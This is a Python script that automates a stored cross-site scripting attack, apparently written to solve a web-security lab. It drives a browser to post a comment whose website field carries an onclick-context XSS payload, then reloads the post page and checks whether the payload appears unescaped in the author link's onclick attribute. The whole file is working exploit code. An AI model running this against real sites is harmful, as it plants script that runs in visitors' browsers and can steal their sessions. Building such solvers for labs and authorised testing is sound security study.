#!/usr/bin/env python3
from urllib.parse import urlparse

from lib.browser import launch
from lib.xss import contexts, driver

VIEW = "/post?postId=1"
NAME = "clickme"
_ONCLICK = (
    "(name) => { const a = [...document.querySelectorAll('a#author')]"
    ".find(e => e.textContent.trim() === name); return a && a.getAttribute('onclick'); }"
)


def solve(args) -> driver.Hit | None:
    host = urlparse(args.url if "//" in args.url else f"//{args.url}").netloc
    payload = contexts.ONCLICK.payloads(args.js)[0]
    with launch(host, session=args.session, headless=not args.headful) as browser:
        p = browser.page
        p.goto(VIEW, wait_until="load")
        p.fill("[name=website]", payload)
        p.fill("[name=name]", NAME)
        p.fill("[name=email]", "x@x.com")
        p.fill("[name=comment]", "x")
        p.click("button[type=submit]")
        p.wait_for_timeout(1000)
        p.goto(VIEW, wait_until="load")
        onclick = p.evaluate(_ONCLICK, NAME)
        if onclick and f"'-{args.js}-'" in onclick:
            return driver.Hit("form", "onclick", payload, VIEW)
    return None


def main() -> None:
    driver.report(solve(driver.arg_parser().parse_args()))


if __name__ == "__main__":
    main()
